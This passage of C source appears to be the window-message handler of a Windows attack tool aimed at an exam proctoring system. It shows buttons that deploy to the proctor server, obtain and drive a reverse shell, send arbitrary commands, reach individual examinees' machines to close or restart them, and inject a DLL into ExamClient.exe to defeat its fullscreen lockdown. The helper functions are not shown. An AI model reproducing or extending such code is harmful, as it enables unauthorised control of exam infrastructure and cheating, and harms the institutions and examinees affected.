    case WM_SHELLOK:
        if (g_curPage == 1) update_page2();
        return 0;

    case WM_COMMAND:
        switch (LOWORD(wp)) {
        case ID_LOCAL_DEPLOY: {
            char ip[64];
            read_ports();
            GetWindowTextA(g_ip, ip, sizeof(ip));
            g_targetIp = inet_addr(ip);
            if (g_targetIp == INADDR_NONE || !private_ip(g_targetIp))
                g_targetIp = inet_addr("127.0.0.1");
            if (!server_ok() && !g_serverRoot[0]) {
                if (!pick_root()) { logmsg("[!] 未选择服务端目录"); return 0; }
            }
            g_deployLocal = 1;
            CreateThread(NULL, 0, deploy_local_thread, NULL, 0, NULL);
            return 0;
        }
        case ID_REMOTE_DEPLOY: {
            char ip[64];
            GetWindowTextA(g_ip, ip, sizeof(ip));
            g_targetIp = inet_addr(ip);
            if (g_targetIp == INADDR_NONE || !private_ip(g_targetIp)) {
                logmsg("[!] %s 被拒绝：仅支持 127/10/172.16-31/192.168", ip);
                return 0;
            }
            read_ports();
            EnableWindow(g_rdeploy, FALSE);
            g_deployLocal = 0;
            CreateThread(NULL, 0, deploy_remote_thread, NULL, 0, NULL);
            return 0;
        }
        case ID_REMOTE_RESTORE: {
            char ip[64];
            read_ports();
            GetWindowTextA(g_ip, ip, sizeof(ip));
            g_targetIp = inet_addr(ip);
            if (g_targetIp == INADDR_NONE || !private_ip(g_targetIp)) {
                logmsg("[!] %s 被拒绝：仅支持 127/10/172.16-31/192.168", ip);
                return 0;
            }
            CreateThread(NULL, 0, restore_remote_thread, NULL, 0, NULL);
            return 0;
        }
        case ID_STOP:
            CreateThread(NULL, 0, stop_server_thread, NULL, 0, NULL);
            return 0;
        case ID_SCAN:
            read_ports();
            EnableWindow(g_scan, FALSE);
            CreateThread(NULL, 0, scan_thread, NULL, 0, NULL);
            return 0;
        case ID_FILES:
            g_fmStudent = 0;
            open_file_manager();
            return 0;
        case ID_SEND: {
            char cmd[1024];
            GetWindowTextA(g_cmd, cmd, sizeof(cmd));
            if (cmd[0]) {
                shell_send_cmd(cmd);
                SetWindowTextA(g_cmd, "");
            }
            return 0;
        }

        /* ---- 考生端 ---- */
        case ID2_REFRESH: {
            char p[16];
            if (g_shell == INVALID_SOCKET) { status2("不可用：请先成功反弹 shell"); return 0; }
            read_ports();
            GetWindowTextA(g2_port, p, sizeof(p));
            g_studentPort = (unsigned short)atoi(p);
            if (!g_studentPort) g_studentPort = 4445;
            EnableWindow(g2_refresh, FALSE);
            status2("正在读取考生名单 ...");
            CreateThread(NULL, 0, refresh_students_thread, NULL, 0, NULL);
            return 0;
        }
        case ID2_LIST:
            if (HIWORD(wp) == LBN_SELCHANGE) update_page2();
            return 0;
        case ID2_PUSH: {
            int sel = (int)SendMessageA(g2_list, LB_GETCURSEL, 0, 0);
            char p[16];
            if (g_shell == INVALID_SOCKET) { status2("不可用：请先成功反弹 shell"); return 0; }
            if (sel == LB_ERR || sel >= g_stuN) { stu_log("[!] 请先选择一个考生"); return 0; }
            if (!g_stu[sel].online) { stu_log("[!] 该考生不在线（无 agent 连接）"); return 0; }
            GetWindowTextA(g2_port, p, sizeof(p));
            g_studentPort = (unsigned short)atoi(p);
            if (!g_studentPort) g_studentPort = 4445;
            {
                stu_cancel();          /* 关掉上一次残留的监听/连接，保证能重新连 */
                g_stuCur = sel;
            }
            SetWindowTextA(g2_log, "");
            show_stu_mode(1);
            CreateThread(NULL, 0, push_student_thread, (LPVOID)(INT_PTR)sel, 0, NULL);
            return 0;
        }
        case ID2_BACK: {
            stu_cancel();
            g_stuCur = -1;
            show_stu_mode(0);
            return 0;
        }
        case ID2_FILES:
            if (g_stMode != 1 || g_student == INVALID_SOCKET) {
                stu_log("[!] 请先连上考生 shell");
                return 0;
            }
            g_fmStudent = 1;
            open_file_manager();
            return 0;
        case ID2_LOCK:
            push_client_async(selected_student(), 1005, "锁定Win键");
            return 0;
        case ID2_UNLOCK:
            push_client_async(selected_student(), 1006, "解除Win键锁定");
            return 0;
        case ID2_CLOSE: {
            int sel = selected_student();
            char m[220];
            if (sel < 0) { stu_log("[!] 请先选择一个考生"); return 0; }
            snprintf(m, sizeof(m), "关闭考生端：%s（座位 %s）？", g_stu[sel].name, g_stu[sel].seat);
            if (MessageBoxA(g_main, zh(m), zh("确认"), MB_YESNO | MB_ICONWARNING) != IDYES)
                return 0;
            push_client_async(sel, 1002, "关闭考生端程序");
            return 0;
        }
        case ID2_RESTART: {
            int sel = selected_student();
            char m[220];
            if (sel < 0) { stu_log("[!] 请先选择一个考生"); return 0; }
            snprintf(m, sizeof(m), "重启考试机：%s（座位 %s）？", g_stu[sel].name, g_stu[sel].seat);
            if (MessageBoxA(g_main, zh(m), zh("确认"), MB_YESNO | MB_ICONWARNING) != IDYES)
                return 0;
            push_client_async(sel, 1004, "重启考试机");
            return 0;
        }
        case ID2_SEND: {
            char cmd[1024];
            GetWindowTextA(g2_cmd, cmd, sizeof(cmd));
            if (cmd[0]) {
                student_send_cmd(cmd);
                SetWindowTextA(g2_cmd, "");
            }
            return 0;
        }

        /* ---- 本地部署 ---- */
        case ID3_SRV_DIR:
            if (pick_root()) {
                SetWindowTextA(g3_srvpath, g_serverRoot);
                g3log("[*] 已选择监考端目录");
            }
            return 0;
        case ID3_SRV_START:
            CreateThread(NULL, 0, start_server_thread, NULL, 0, NULL);
            return 0;
        case ID3_SRV_STOP:
            CreateThread(NULL, 0, stop_server_thread, NULL, 0, NULL);
            g3log("[*] 已请求停止监考端");
            return 0;
        case ID3_CLI_DIR:
            if (pick_client_root()) {
                SetWindowTextA(g3_clipath, g_clientRoot);
                g3log("[*] 已选择考生端目录");
            } else {
                g3log("[!] 目录无效（需包含 bin\\ExamClient.exe）");
            }
            return 0;
        case ID3_CLI_START:
            CreateThread(NULL, 0, start_clients_thread, NULL, 0, NULL);
            return 0;
        case ID3_CLI_STOP:
            CreateThread(NULL, 0, stop_client_thread, NULL, 0, NULL);
            return 0;
        case ID3_QUICK:
            CreateThread(NULL, 0, quick_launch_thread, NULL, 0, NULL);
            return 0;
        case ID3_EXPORT:
            export_logs_dialog();
            return 0;
        case ID3_NOFS:
            if (SendMessageA(g3_nofs, BM_GETCHECK, 0, 0) == BST_CHECKED) {
                int n = inject_nofs_running();
                if (n > 0) {
                    char m[96];
                    snprintf(m, sizeof(m), "[*] 已向 %d 个考生端进程注入取消全屏 DLL", n);
                    g3log(m);
                } else if (find_process("ExamClient.exe")) {
                    g3log("[!] DLL 注入失败，仅使用外部窗口兜底");
                } else {
                    g3log("[*] 未发现运行中的考生端，启动时会自动注入");
                }
                /* 注入成功也开外部兜底：DLL 可能因为时序错过窗体创建 */
                start_nofs_watch();
            } else {
                g_nofsOn = 0;
                g3log("[*] 已关闭全屏取消（已注入的进程需重启考生端恢复）");
            }
            return 0;
        }
        return 0;

    case WM_DESTROY:
        if (g_origLocal) free(g_origLocal);
        if (g_origRemote) free(g_origRemote);
        if (g_shell != INVALID_SOCKET) closesocket(g_shell);
        if (g_student != INVALID_SOCKET) closesocket(g_student);
        if (g_uiFont) DeleteObject(g_uiFont);
        if (g_monoFont && g_monoFont != g_uiFont) DeleteObject(g_monoFont);
        free(g_page[0]); free(g_page[1]); free(g_page[2]);
        DeleteCriticalSection(&g_capLock);
        WSACleanup();
        PostQuitMessage(0);
        return 0;
    }
    return DefWindowProcA(hwnd, msg, wp, lp);
}
